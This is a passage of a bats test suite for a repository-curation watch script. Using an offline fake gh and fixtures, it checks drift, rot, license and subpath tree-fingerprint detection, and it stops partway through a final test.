#!/usr/bin/env bats

# =============================================================================
# Tests for scripts/curation-watch.sh (Slice 3a, specs/marketplace-curation-engine).
#
# Fully OFFLINE + DETERMINISTIC: `gh` is a fake on PATH that maps each `gh api
# <path>` to a fixture file (missing fixture → exit 1, i.e. a 404 / error), and
# CURATION_NOW pins "today". A tiny throwaway registry + an empty presets dir
# isolate each test to exactly the targets it declares. No network, no LLM.
# =============================================================================

load 'test_helper'

WATCH="$BATS_TEST_DIRNAME/../scripts/curation-watch.sh"
THRESHOLDS="$BATS_TEST_DIRNAME/../.claude/curation/trust-thresholds.json"

setup() {
    setup_test_dir
    mkdir -p "$TEST_DIR/fakebin" "$TEST_DIR/fx" "$TEST_DIR/presets"
    cat > "$TEST_DIR/fakebin/gh" <<EOF
#!/usr/bin/env bash
[ "\$1" = "api" ] || { echo "fake gh: bad call \$*" >&2; exit 1; }
f="$TEST_DIR/fx/\$(printf '%s' "\$2" | tr '/' '_')"
if [ -f "\$f" ]; then cat "\$f"; exit 0; fi
# Default: git-trees lists an empty tree (no exec surface); else 404.
case "\$2" in
    *git/trees/*) echo '{"tree":[],"truncated":false}'; exit 0 ;;
    *) echo "fake gh: 404 \$2" >&2; exit 1 ;;
esac
EOF
    chmod +x "$TEST_DIR/fakebin/gh"
}

teardown() { teardown_test_dir; }

# gh_fixture <api-path> <json> — register a canned response for `gh api <path>`.
gh_fixture() {
    printf '%s' "$2" > "$TEST_DIR/fx/$(printf '%s' "$1" | tr '/' '_')"
}

# repo_meta <stars> <pushed> <archived> <spdx> — a GitHub repo JSON body.
repo_meta() {
    jq -cn --argjson s "$1" --arg p "$2" --argjson a "$3" --arg l "$4" \
        '{stargazers_count:$s, forks_count:1, pushed_at:$p, archived:$a, license:{spdx_id:$l}}'
}

# registry_one <vendorId> <pinnedRef> <track> — a one-record registry with a
# stale lastVerified (2026-01-01) so refresh is observable.
registry_one() {
    jq -cn --arg v "$1" --arg p "$2" --arg t "$3" '
      {version:"1.0.0", records:[
        {foundationSkill:"x", vendorId:$v, vendorUrl:("https://github.com/"+$v),
         pinnedRef:$p, trustTrack:$t, trustVerdict:"pass", provenance:"Acme",
         adviceNeutrality:"pass", lastVerified:"2026-01-01", status:"candidate",
         sourceAudit:"t", flags:[]}]}' > "$TEST_DIR/registry.json"
}

# run_watch <extra args...> — run the watch offline with "now" pinned.
run_watch() {
    run env PATH="$TEST_DIR/fakebin:$PATH" CURATION_NOW=2026-06-13 \
        CURATION_GH_RETRIES=1 CURATION_GH_BACKOFF=0 CURATION_THRESHOLDS="$THRESHOLDS" \
        bash "$WATCH" --registry "$TEST_DIR/registry.json" --presets-dir "$TEST_DIR/presets" "$@"
}

# =============================================================================
# drift / clean
# =============================================================================

@test "watch: flags content-drift when the current ref moved beyond the pin (re-pin)" {
    registry_one "acme/x" "v1.0.0" authority
    gh_fixture "repos/acme/x" "$(repo_meta 82 '2026-06-12T00:00:00Z' false MIT)"
    gh_fixture "repos/acme/x/releases/latest" '{"tag_name":"v1.2.0"}'
    run_watch
    [[ "$status" -eq 0 ]]
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].proposedAction')" == "re-pin" ]]
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].currentRef')" == "v1.2.0" ]]
}

@test "watch: a healthy repo still pinned to the current ref produces NO finding (no noise)" {
    registry_one "acme/x" "v1.2.0" authority
    gh_fixture "repos/acme/x" "$(repo_meta 82 '2026-06-12T00:00:00Z' false MIT)"
    gh_fixture "repos/acme/x/releases/latest" '{"tag_name":"v1.2.0"}'
    run_watch
    [[ "$status" -eq 0 ]]
    [[ "$(printf '%s' "$output" | jq -r '.findingCount')" -eq 0 ]]
}

# =============================================================================
# rot: archived / stale / below-bar
# =============================================================================

@test "watch: flags an archived repo as rot (propose-only)" {
    registry_one "acme/dead" "v1.0.0" authority
    gh_fixture "repos/acme/dead" "$(repo_meta 5000 '2026-06-10T00:00:00Z' true MIT)"
    gh_fixture "repos/acme/dead/releases/latest" '{"tag_name":"v1.0.0"}'
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "rot" ]]
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].verdict')" == "fail" ]]
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].proposedAction')" == "propose" ]]
    [[ "$output" == *"archived"* ]]
}

@test "watch: flags an abandoned (stale) repo as rot" {
    registry_one "acme/stale" "v1.0.0" authority
    gh_fixture "repos/acme/stale" "$(repo_meta 5000 '2024-01-01T00:00:00Z' false MIT)"
    gh_fixture "repos/acme/stale/releases/latest" '{"tag_name":"v1.0.0"}'
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "rot" ]]
    [[ "$output" == *"stale:"* ]]
}

@test "watch: a below-bar community repo is rot (fail) even if still on its pin" {
    registry_one "person/small" "v1.0.0" community
    gh_fixture "repos/person/small" "$(repo_meta 100 '2026-06-10T00:00:00Z' false MIT)"
    gh_fixture "repos/person/small/releases/latest" '{"tag_name":"v1.0.0"}'
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "rot" ]]
    [[ "$output" == *"below-popularity-bar"* ]]
}

# =============================================================================
# no-noise: a standing soft flag (e.g. missing license) is NOT re-surfaced
# =============================================================================

@test "watch: a healthy repo with a standing soft flag (no license) is NOT surfaced" {
    registry_one "acme/nolicense" "v1.2.0" authority
    gh_fixture "repos/acme/nolicense" "$(repo_meta 82 '2026-06-12T00:00:00Z' false NONE)"
    gh_fixture "repos/acme/nolicense/releases/latest" '{"tag_name":"v1.2.0"}'
    run_watch
    [[ "$status" -eq 0 ]]
    [[ "$(printf '%s' "$output" | jq -r '.findingCount')" -eq 0 ]]
    [[ "$(printf '%s' "$output" | jq -r '.counts.flag')" -eq 1 ]]
}

# =============================================================================
# fail-safe / SHA pins
# =============================================================================

@test "watch: a gh error becomes an 'error' finding and the run still completes (fail-safe)" {
    registry_one "acme/gone" "v1.0.0" authority
    # No fixtures registered → fake gh returns 404/non-zero for every call.
    run_watch
    [[ "$status" -eq 0 ]]
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "error" ]]
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].proposedAction')" == "propose" ]]
    [[ "$output" == *"gh-unavailable"* ]]
}

@test "watch: a SHA-pinned repo drifts when HEAD has advanced" {
    registry_one "acme/sha" "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" authority
    gh_fixture "repos/acme/sha" "$(repo_meta 82 '2026-06-12T00:00:00Z' false MIT)"
    gh_fixture "repos/acme/sha/commits/HEAD" '{"sha":"bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"}'
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].currentRef')" == "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb" ]]
}

# =============================================================================
# lastVerified idempotent update + --dry-run
# =============================================================================

@test "watch: refreshes lastVerified on the scored record" {
    registry_one "acme/x" "v1.2.0" authority
    gh_fixture "repos/acme/x" "$(repo_meta 82 '2026-06-12T00:00:00Z' false MIT)"
    gh_fixture "repos/acme/x/releases/latest" '{"tag_name":"v1.2.0"}'
    run_watch
    [[ "$(jq -r '.records[0].lastVerified' "$TEST_DIR/registry.json")" == "2026-06-13" ]]
}

@test "watch: --dry-run does NOT touch lastVerified" {
    registry_one "acme/x" "v1.2.0" authority
    gh_fixture "repos/acme/x" "$(repo_meta 82 '2026-06-12T00:00:00Z' false MIT)"
    gh_fixture "repos/acme/x/releases/latest" '{"tag_name":"v1.2.0"}'
    run_watch --dry-run
    [[ "$(jq -r '.records[0].lastVerified' "$TEST_DIR/registry.json")" == "2026-01-01" ]]
}

# =============================================================================
# digest artifact (json + markdown)
# =============================================================================

@test "watch: --digest-dir writes both digest.json and digest.md" {
    registry_one "acme/x" "v1.0.0" authority
    gh_fixture "repos/acme/x" "$(repo_meta 82 '2026-06-12T00:00:00Z' false MIT)"
    gh_fixture "repos/acme/x/releases/latest" '{"tag_name":"v1.2.0"}'
    run_watch --digest-dir "$TEST_DIR/digest"
    [[ "$status" -eq 0 ]]
    [ -f "$TEST_DIR/digest/digest.json" ]
    [ -f "$TEST_DIR/digest/digest.md" ]
    [[ "$(jq -r '.findings[0].type' "$TEST_DIR/digest/digest.json")" == "drift" ]]
    grep -q "acme/x" "$TEST_DIR/digest/digest.md"
}

@test "watch: an all-clean run writes a no-noise markdown digest" {
    registry_one "acme/x" "v1.2.0" authority
    gh_fixture "repos/acme/x" "$(repo_meta 82 '2026-06-12T00:00:00Z' false MIT)"
    gh_fixture "repos/acme/x/releases/latest" '{"tag_name":"v1.2.0"}'
    run_watch --digest-dir "$TEST_DIR/digest"
    grep -q "No rot or drift detected" "$TEST_DIR/digest/digest.md"
}

# =============================================================================
# dedupe
# =============================================================================

@test "watch: --thresholds as the last argument errors cleanly (no hang)" {
    registry_one "acme/x" "v1.0.0" authority
    # The empty-path guard exits 2 before any loop can spin, so this returns
    # immediately — no `timeout` wrapper needed (and `timeout` is absent on
    # stock macOS, which must stay green).
    run env PATH="$TEST_DIR/fakebin:$PATH" \
        bash "$WATCH" --registry "$TEST_DIR/registry.json" --thresholds
    [[ "$status" -eq 2 ]]
}

@test "watch: does NOT refresh lastVerified for a gh-errored (unverified) record" {
    jq -cn '
      {version:"1.0.0", records:[
        {foundationSkill:"ok", vendorId:"acme/ok", vendorUrl:"https://github.com/acme/ok",
         pinnedRef:"v1.0.0", trustTrack:"authority", trustVerdict:"pass", provenance:"A",
         adviceNeutrality:"pass", lastVerified:"2026-01-01", status:"candidate", sourceAudit:"t", flags:[]},
        {foundationSkill:"gone", vendorId:"acme/gone", vendorUrl:"https://github.com/acme/gone",
         pinnedRef:"v1.0.0", trustTrack:"authority", trustVerdict:"pass", provenance:"A",
         adviceNeutrality:"pass", lastVerified:"2026-01-01", status:"candidate", sourceAudit:"t", flags:[]}]}' \
        > "$TEST_DIR/registry.json"
    # only acme/ok has fixtures; acme/gone gh-errors
    gh_fixture "repos/acme/ok" "$(repo_meta 82 '2026-06-12T00:00:00Z' false MIT)"
    gh_fixture "repos/acme/ok/releases/latest" '{"tag_name":"v1.0.0"}'
    run_watch
    [[ "$(jq -r '.records[] | select(.vendorId=="acme/ok").lastVerified' "$TEST_DIR/registry.json")" == "2026-06-13" ]]
    [[ "$(jq -r '.records[] | select(.vendorId=="acme/gone").lastVerified' "$TEST_DIR/registry.json")" == "2026-01-01" ]]
}

@test "watch: a mixed run counts and surfaces the right subset (clean+rot+drift)" {
    jq -cn '
      {version:"1.0.0", records:[
        {foundationSkill:"c", vendorId:"acme/clean", vendorUrl:"https://github.com/acme/clean",
         pinnedRef:"v2.0.0", trustTrack:"authority", trustVerdict:"pass", provenance:"A",
         adviceNeutrality:"pass", lastVerified:"2026-01-01", status:"candidate", sourceAudit:"t", flags:[]},
        {foundationSkill:"r", vendorId:"acme/rot", vendorUrl:"https://github.com/acme/rot",
         pinnedRef:"v1.0.0", trustTrack:"authority", trustVerdict:"pass", provenance:"A",
         adviceNeutrality:"pass", lastVerified:"2026-01-01", status:"candidate", sourceAudit:"t", flags:[]},
        {foundationSkill:"d", vendorId:"acme/drift", vendorUrl:"https://github.com/acme/drift",
         pinnedRef:"v1.0.0", trustTrack:"authority", trustVerdict:"pass", provenance:"A",
         adviceNeutrality:"pass", lastVerified:"2026-01-01", status:"candidate", sourceAudit:"t", flags:[]}]}' \
        > "$TEST_DIR/registry.json"
    gh_fixture "repos/acme/clean" "$(repo_meta 90 '2026-06-12T00:00:00Z' false MIT)"
    gh_fixture "repos/acme/clean/releases/latest" '{"tag_name":"v2.0.0"}'
    gh_fixture "repos/acme/rot" "$(repo_meta 90 '2026-06-12T00:00:00Z' true MIT)"
    gh_fixture "repos/acme/rot/releases/latest" '{"tag_name":"v1.0.0"}'
    gh_fixture "repos/acme/drift" "$(repo_meta 90 '2026-06-12T00:00:00Z' false MIT)"
    gh_fixture "repos/acme/drift/releases/latest" '{"tag_name":"v3.0.0"}'
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.scope.targets')" -eq 3 ]]
    [[ "$(printf '%s' "$output" | jq -r '.counts.clean')" -eq 1 ]]
    [[ "$(printf '%s' "$output" | jq -r '.counts.rot')" -eq 1 ]]
    [[ "$(printf '%s' "$output" | jq -r '.counts.drift')" -eq 1 ]]
    [[ "$(printf '%s' "$output" | jq -r '.findingCount')" -eq 2 ]]
    [[ "$(printf '%s' "$output" | jq -r '[.findings[].type] | sort | join(",")')" == "drift,rot" ]]
}

@test "watch: collects and scores a target sourced from a preset recommendation" {
    echo '{"version":"1.0.0","records":[]}' > "$TEST_DIR/registry.json"
    jq -cn '{name:"p", recommendedVendorSkills:[
        {id:"acme/from-preset", url:"https://github.com/acme/from-preset", rationale:"r",
         condition:"always", pinnedRef:"v1.0.0", trustTrack:"authority", provenance:"A",
         lastVerified:"2026-01-01"}]}' > "$TEST_DIR/presets/p.json"
    gh_fixture "repos/acme/from-preset" "$(repo_meta 82 '2026-06-12T00:00:00Z' false MIT)"
    gh_fixture "repos/acme/from-preset/releases/latest" '{"tag_name":"v2.0.0"}'
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.scope.targets')" -eq 1 ]]
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].subject')" == "acme/from-preset" ]]
}

@test "watch: a tag pin on a repo with NO releases is not falsely flagged as drift" {
    registry_one "acme/notags" "v1.0.0" authority
    gh_fixture "repos/acme/notags" "$(repo_meta 82 '2026-06-12T00:00:00Z' false MIT)"
    # no releases/latest fixture → gh 404 → current ref unresolved → no drift
    run_watch
    [[ "$status" -eq 0 ]]
    [[ "$(printf '%s' "$output" | jq -r '.findingCount')" -eq 0 ]]
}

# =============================================================================
# subpath-scoped drift (sha pins on monorepo subpath skills, e.g.
# anthropics/claude-code/plugins/frontend-design): a repo-level HEAD move whose
# commits never touch the pinned subpath(s) is NOT drift — it re-proposed a
# no-op re-pin every night. Scoped via ONE compare call, fail-safe toward drift.
# =============================================================================

OLD_SHA="aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
NEW_SHA="bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"

# subpath_target <vendorId> — one-record registry pinned OLD_SHA + the repo-meta
# and commits/HEAD fixtures that make the repo healthy and moved to NEW_SHA.
subpath_target() {
    registry_one "$1" "$OLD_SHA" authority
    gh_fixture "repos/acme/mono" "$(repo_meta 82 '2026-06-12T00:00:00Z' false MIT)"
    gh_fixture "repos/acme/mono/commits/HEAD" "{\"sha\":\"$NEW_SHA\"}"
}

# per-skill licensing: the repo root carries no license, each subpath does
# (anthropics/skills). Registers everything EXCEPT a root contents listing, so
# the root license probe 404s exactly as it does against the real repo.
subpath_unlicensed_root() {
    registry_one "$1" "$OLD_SHA" authority
    gh_fixture "repos/acme/mono" "$(repo_meta 9000 '2026-06-12T00:00:00Z' false NONE)"
    gh_fixture "repos/acme/mono/commits/HEAD" "{\"sha\":\"$NEW_SHA\"}"
    gh_fixture "repos/acme/mono/compare/$OLD_SHA...$NEW_SHA" \
        '{"files":[{"filename":"plugins/x/SKILL.md"}]}'
}

@test "watch: a subpath skill licensed only inside its subpath is re-pinnable" {
    # The whole point. anthropics/skills was read as unlicensed because the probe
    # only ever asked the repo ROOT, so its drift could never leave propose-only
    # and it re-surfaced in the digest every single night.
    subpath_unlicensed_root "acme/mono/plugins/x"
    gh_fixture "repos/acme/mono/contents/plugins/x" \
        '[{"name":"LICENSE.txt","type":"file"},{"name":"SKILL.md","type":"file"}]'
    run_watch
    [[ "$status" -eq 0 ]]
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].verdict')" == "pass" ]]
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].proposedAction')" == "re-pin" ]]
    [[ "$output" == *"subpath-license"* ]]
}

@test "watch: a subpath skill with NO license anywhere stays propose-only" {
    # The counterpart that keeps the widening honest: nothing is waved through
    # just because the record happens to be subpath-scoped.
    subpath_unlicensed_root "acme/mono/plugins/x"
    gh_fixture "repos/acme/mono/contents/plugins/x" \
        '[{"name":"SKILL.md","type":"file"}]'
    run_watch
    [[ "$status" -eq 0 ]]
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].verdict')" == "flag" ]]
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].proposedAction')" == "propose" ]]
    [[ "$output" == *"missing-license"* ]]
}

@test "watch: a sha-pin subpath skill is NOT drift when the compare never touches its subpath" {
    subpath_target "acme/mono/plugins/x"
    gh_fixture "repos/acme/mono/compare/$OLD_SHA...$NEW_SHA" \
        '{"files":[{"filename":"docs/other.md"},{"filename":"src/main.js"}]}'
    run_watch
    [[ "$status" -eq 0 ]]
    [[ "$(printf '%s' "$output" | jq -r '.findingCount')" -eq 0 ]]
}

@test "watch: a sha-pin subpath skill IS drift when a compare file falls under its subpath" {
    subpath_target "acme/mono/plugins/x"
    gh_fixture "repos/acme/mono/compare/$OLD_SHA...$NEW_SHA" \
        '{"files":[{"filename":"docs/other.md"},{"filename":"plugins/x/SKILL.md"}]}'
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].currentRef')" == "$NEW_SHA" ]]
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].proposedAction')" == "re-pin" ]]
}

@test "watch: subpath prefix match is path-boundary-safe (skills != skills-extra)" {
    subpath_target "acme/mono/skills"
    gh_fixture "repos/acme/mono/compare/$OLD_SHA...$NEW_SHA" \
        '{"files":[{"filename":"skills-extra/f.md"}]}'
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findingCount')" -eq 0 ]]
}

@test "watch: a '+'-joined multi-subpath record drifts when ANY of its subpaths is touched" {
    subpath_target "acme/mono/cro+analytics"
    gh_fixture "repos/acme/mono/compare/$OLD_SHA...$NEW_SHA" \
        '{"files":[{"filename":"analytics/SKILL.md"}]}'
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
}

@test "watch: a file RENAMED OUT of the subpath counts as touching it" {
    subpath_target "acme/mono/skills"
    gh_fixture "repos/acme/mono/compare/$OLD_SHA...$NEW_SHA" \
        '{"files":[{"filename":"attic/old.md","previous_filename":"skills/old.md"}]}'
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
}

# The two arms below are about the compare route giving up. Since the tree
# fingerprint became its fallback, giving up is no longer the end of the story:
# each states that when NEITHER route resolves, the drift is kept. Registering a
# subtree fixture here would legitimately flip them — see the fingerprint block
# further down, which asserts the opposite outcome from the very same input.

@test "watch: neither route resolving keeps the drift — unfetchable compare, no fingerprint" {
    subpath_target "acme/mono/plugins/x"
    # no compare fixture → gh 404; no contents/… fixture → fingerprint unresolvable
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
}

@test "watch: neither route resolving keeps the drift — truncated compare, no fingerprint" {
    subpath_target "acme/mono/plugins/x"
    gh_fixture "repos/acme/mono/compare/$OLD_SHA...$NEW_SHA" \
        "$(jq -cn '{files: [range(300) | {filename: "other/f\(.).md"}]}')"
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
}

# =============================================================================
# subpath drift by TREE FINGERPRINT — the compare API caps `.files` at 300, so
# on a busy monorepo the scoped check above returns "unknown" and the drift is
# kept: measured on anthropics/claude-code, where a range with exactly 300
# returned files and ZERO files under plugins/frontend-design re-pinned a
# byte-identical subtree (PR #562, 4 of 9 entries). The subtree's tree SHA has
# no such cap, so it answers where the file list cannot. Compare stays the first
# and cheapest question; fingerprints are consulted only when it says "unknown".
# =============================================================================

# trunc_compare — a 300-file compare (the cap) whose files are all OUT of scope:
# decisive-looking, but truncated, so the file list alone must stay "unknown".
trunc_compare() {
    gh_fixture "repos/acme/mono/compare/$OLD_SHA...$NEW_SHA" \
        "$(jq -cn '{files: [range(300) | {filename: "other/f\(.).md"}]}')"
}

# subtree_fx <ref> <parent> <child> <sha> — the parent dir listing that carries
# <child>'s tree SHA at <ref>, exactly as `contents/<parent>?ref=<ref>` returns.
subtree_fx() {
    gh_fixture "repos/acme/mono/contents/$2?ref=$1" \
        "$(jq -cn --arg n "$3" --arg s "$4" '[{name:$n, type:"dir", sha:$s},
                                              {name:"README.md", type:"file", sha:"ffff"}]')"
}

TREE_A="1111111111111111111111111111111111111111"
TREE_B="2222222222222222222222222222222222222222"

@test "watch: a truncated compare is RESOLVED by the subtree fingerprint — identical subtree is NOT drift" {
    subpath_target "acme/mono/plugins/x"
    trunc_compare
    subtree_fx "$OLD_SHA" plugins x "$TREE_A"
    subtree_fx "$NEW_SHA" plugins x "$TREE_A"
    run_watch
    [[ "$status" -eq 0 ]]
    [[ "$(printf '%s' "$output" | jq -r '.findingCount')" -eq 0 ]]
}

@test "watch: a fingerprint-suppressed drift still refreshes lastVerified" {
    # The guarantee the suppression rests on. Suppressing the drift must not
    # also stop the clock: the repo WAS reached and scored this run, so the
    # record stays demonstrably verified even though its pin does not move.
    # Without this, a subpath whose tree never changes would look abandoned.
    subpath_target "acme/mono/plugins/x"
    trunc_compare
    subtree_fx "$OLD_SHA" plugins x "$TREE_A"
    subtree_fx "$NEW_SHA" plugins x "$TREE_A"
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findingCount')" -eq 0 ]]
    [[ "$(jq -r '.records[0].lastVerified' "$TEST_DIR/registry.json")" == "2026-06-13" ]]
}

@test "watch: a truncated compare with a CHANGED subtree fingerprint IS drift" {
    subpath_target "acme/mono/plugins/x"
    trunc_compare
    subtree_fx "$OLD_SHA" plugins x "$TREE_A"
    subtree_fx "$NEW_SHA" plugins x "$TREE_B"
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].proposedAction')" == "re-pin" ]]
}

@test "watch: an UNFETCHABLE compare is also resolved by the fingerprint (identical → no drift)" {
    subpath_target "acme/mono/plugins/x"
    # no compare fixture at all → the file-list route cannot answer
    subtree_fx "$OLD_SHA" plugins x "$TREE_A"
    subtree_fx "$NEW_SHA" plugins x "$TREE_A"
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findingCount')" -eq 0 ]]
}

@test "watch: an API ERROR BODY is never read as a fingerprint (only 40-hex resolves)" {
    # The trap this guard was written against: `gh api` prints a JSON error body
    # on a bad ref, so an emptiness check passes it through and two error bodies
    # compare EQUAL — a silent false suppression. Only 40 hex chars may resolve.
    subpath_target "acme/mono/plugins/x"
    trunc_compare
    gh_fixture "repos/acme/mono/contents/plugins?ref=$OLD_SHA" \
        '{"message":"No commit found for the ref","status":"404"}'
    gh_fixture "repos/acme/mono/contents/plugins?ref=$NEW_SHA" \
        '{"message":"No commit found for the ref","status":"404"}'
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
}

@test "watch: a dir listing that is an OBJECT, not an array, never resolves a fingerprint" {
    # The contents endpoint returns an ARRAY for a directory. A JSON OBJECT whose
    # values happen to look like entries would otherwise be walked and yield a
    # well-formed sha — identical at both refs, so a silent false suppression.
    # This arm is what makes the array-shape check load-bearing rather than
    # decorative: without it, this test goes green with NO drift.
    subpath_target "acme/mono/plugins/x"
    trunc_compare
    for ref in "$OLD_SHA" "$NEW_SHA"; do
        gh_fixture "repos/acme/mono/contents/plugins?ref=$ref" \
            "$(jq -cn --arg s "$TREE_A" '{entry:{name:"x", type:"dir", sha:$s}}')"
    done
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
}

@test "watch: a MALFORMED sha in the tree listing never resolves a fingerprint" {
    # Reaches the 40-hex validation itself. The `type == "array"` check above
    # already turns an error BODY into "unresolved", so without this arm the hex
    # guard would never be exercised by any test — proven by mutation: removing
    # the validation left the error-body test green.
    subpath_target "acme/mono/skills"
    trunc_compare
    for ref in "$OLD_SHA" "$NEW_SHA"; do
        gh_fixture "repos/acme/mono/git/trees/$ref" \
            '{"truncated":false,"tree":[{"path":"skills","type":"tree","sha":"not-a-sha"}]}'
    done
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
}

@test "watch: a SHORT sha in the tree listing never resolves a fingerprint" {
    # Same guard, the other half: 8 valid hex chars are still not a tree SHA.
    # Two identical short shas would otherwise compare EQUAL and suppress.
    subpath_target "acme/mono/skills"
    trunc_compare
    for ref in "$OLD_SHA" "$NEW_SHA"; do
        gh_fixture "repos/acme/mono/git/trees/$ref" \
            '{"truncated":false,"tree":[{"path":"skills","type":"tree","sha":"deadbeef"}]}'
    done
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
}

@test "watch: a fingerprint that resolves at only ONE ref stays fail-safe drift" {
    subpath_target "acme/mono/plugins/x"
    trunc_compare
    subtree_fx "$OLD_SHA" plugins x "$TREE_A"
    # nothing registered for NEW_SHA → unresolved → never suppress
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
}

@test "watch: a fingerprint unresolvable at the OLD ref stays fail-safe drift" {
    # The mirror of the ONE-ref arm above. Mutation showed the two refs need
    # separate arms: a test that only starves the NEW ref leaves the OLD ref's
    # own fail-safe untested, and it can be deleted with every test still green.
    subpath_target "acme/mono/plugins/x"
    trunc_compare
    # nothing registered for OLD_SHA; only the new ref resolves
    subtree_fx "$NEW_SHA" plugins x "$TREE_A"
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
}

@test "watch: a BLOB where the root tree should hold a tree never resolves a fingerprint" {
    # `git/trees` lists blobs and trees alike. A file named like the subpath
    # carries a perfectly valid 40-hex blob SHA — identical at both refs, so
    # without the type check it would compare equal and suppress the drift.
    subpath_target "acme/mono/skills"
    trunc_compare
    for ref in "$OLD_SHA" "$NEW_SHA"; do
        gh_fixture "repos/acme/mono/git/trees/$ref" \
            "$(jq -cn --arg s "$TREE_A" '{truncated:false, tree:[{path:"skills", type:"blob", sha:$s}]}')"
    done
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
}

@test "watch: a multi-subpath record needs EVERY subtree identical to be suppressed" {
    subpath_target "acme/mono/cro+analytics"
    trunc_compare
    gh_fixture "repos/acme/mono/git/trees/$OLD_SHA" \
        "$(jq -cn --arg a "$TREE_A" --arg b "$TREE_A" '{truncated:false, tree:[
             {path:"cro", type:"tree", sha:$a}, {path:"analytics", type:"tree", sha:$b}]}')"
    gh_fixture "repos/acme/mono/git/trees/$NEW_SHA" \
        "$(jq -cn --arg a "$TREE_A" --arg b "$TREE_B" '{truncated:false, tree:[
             {path:"cro", type:"tree", sha:$a}, {path:"analytics", type:"tree", sha:$b}]}')"
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
}

@test "watch: a multi-subpath record with ALL subtrees identical is NOT drift" {
    subpath_target "acme/mono/cro+analytics"
    trunc_compare
    for ref in "$OLD_SHA" "$NEW_SHA"; do
        gh_fixture "repos/acme/mono/git/trees/$ref" \
            "$(jq -cn --arg a "$TREE_A" --arg b "$TREE_B" '{truncated:false, tree:[
                 {path:"cro", type:"tree", sha:$a}, {path:"analytics", type:"tree", sha:$b}]}')"
    done
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findingCount')" -eq 0 ]]
}

@test "watch: a TRUNCATED root tree listing never resolves a fingerprint (fail-safe)" {
    # The same cap, one level down: the trees API sets `truncated` and the guard
    # must refuse it rather than conclude from a partial listing.
    subpath_target "acme/mono/skills"
    trunc_compare
    for ref in "$OLD_SHA" "$NEW_SHA"; do
        gh_fixture "repos/acme/mono/git/trees/$ref" \
            "$(jq -cn --arg a "$TREE_A" '{truncated:true, tree:[{path:"skills", type:"tree", sha:$a}]}')"
    done
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
}

@test "watch: a subpath entry that is a FILE, not a tree, never resolves a fingerprint" {
    subpath_target "acme/mono/plugins/x"
    trunc_compare
    for ref in "$OLD_SHA" "$NEW_SHA"; do
        gh_fixture "repos/acme/mono/contents/plugins?ref=$ref" \
            "$(jq -cn --arg s "$TREE_A" '[{name:"x", type:"file", sha:$s}]')"
    done
    run_watch
    [[ "$(printf '%s' "$output" | jq -r '.findings[0].type')" == "drift" ]]
}

@test "watch: a repo ALSO watched as a whole-repo record keeps repo-level drift" {
    # Two records, same repo+pin: one subpath, one root → any repo change is
    # relevant; the subpath filter must NOT engage.
    jq -cn --arg p "$OLD_SHA" '{version:"1.0.0", records:[
        {foundationSkill:"x", vendorId:"acme/mono/plugins/x",
         vendorUrl:"https://github.com/acme/mono", pinnedRef:$p,
         trustTrack:"authority", trustVerdict:"pass", provenance:"Acme",
         adviceNeutrality:"pass", lastVerified:"2026-01-01", status:"candidate",
         sourceAudit:"t", flags:[]},
        {foundationSkill:"y", vendorId:"acme/mono",
         vendorUrl:"https://github.com/acme/mono", pinnedRef:$p,
         trustTrack:"authority", trustVerdict:"pass", provenance:"Acme",
         adviceNeutrality:"pass", lastVerified:"2026-01-01", status:"candidate",
         sourceAudit:"t", flags:[]}]}' > "$TEST_DIR/registry.json"
